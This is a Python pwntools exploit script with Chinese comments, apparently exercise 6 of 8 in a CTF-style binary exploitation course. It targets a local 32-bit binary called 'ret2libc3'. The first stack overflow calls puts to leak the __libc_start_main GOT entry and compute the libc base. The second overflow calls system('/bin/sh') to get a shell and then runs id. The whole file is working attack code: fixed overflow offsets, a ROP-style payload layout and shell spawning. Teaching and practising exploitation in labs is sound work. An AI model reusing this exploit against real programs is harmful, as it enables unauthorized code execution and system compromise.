#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 基础题 6：ret2libc3
#   题目：既没有 system 也没有 "/bin/sh"，但程序导入了 puts。
#   思路：第一次溢出 puts(__libc_start_main@got) 泄露真实地址 → 算出 libc 基址；
#         返回 main 打第二次，用算出来的 system + "/bin/sh" 拿 shell。
#   注意：main 序言按 16 字节对齐栈，第一次进入 main 偏移 112，
#         第二次由 puts 的 ret 进入时偏移变成 104（gdb 实测）。
import time
from pwn import *
from _ui import title, kv, step, note, result, show_checksec

context.log_level = 'error'
context.binary = elf = ELF('../ret2libc3/ret2libc3')

OFF1 = 112                            # 第一次进入 main
OFF2 = 104                            # 第二次进入 main
libc = ELF('/lib/i386-linux-gnu/libc.so.6', checksec=False)
PUTS_PLT = elf.plt['puts']
MAIN = elf.symbols['main']
GOT = elf.got['__libc_start_main']

title("6/8", 'ret2libc3 —— 泄露 libc 基址，二次劫持')
show_checksec(elf)
kv("关键地址", "puts@plt=%#x  main=%#x  __libc_start_main@got=%#x" % (PUTS_PLT, MAIN, GOT))
kv("溢出偏移", "第一次 %d 字节，第二次 %d 字节（栈对齐不同）" % (OFF1, OFF2))

io = process(elf.path)
io.recvuntil(b'Can you find it !?')

step("阶段一：puts(__libc_start_main@got) 泄露 libc 地址")
note("'A' * %d + p32(puts@plt) + p32(main) + p32(got)" % OFF1)
note("返回地址之后先放 main，泄露完回到 main 重新触发漏洞")
io.sendline(b'A' * OFF1 + p32(PUTS_PLT) + p32(MAIN) + p32(GOT))

leak = u32(io.recvn(4))
libc_base = leak - libc.symbols['__libc_start_main']
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))
print("     leak __libc_start_main = %#x" % leak)
print("     libc base             = %#x" % libc_base)
print("     system                = %#x" % system)
print("     \"/bin/sh\"             = %#x" % binsh)
note("减掉 libc 里的固定偏移就得到基址，再加 system / \"/bin/sh\" 的偏移")

io.recvuntil(b'Can you find it !?')

step("阶段二：用前面算出的地址调用 system(\"/bin/sh\")")
note("第二次进入 main，偏移变成 %d" % OFF2)
io.sendline(b'A' * OFF2 + p32(system) + p32(0xdeadbeef) + p32(binsh))

time.sleep(0.3)
step("已进入 shell，执行 id 验证：")
io.sendline(b'echo "===PWNED by ret2libc3==="; id; exit')
result(io.recvall(timeout=5).decode('latin-1'))
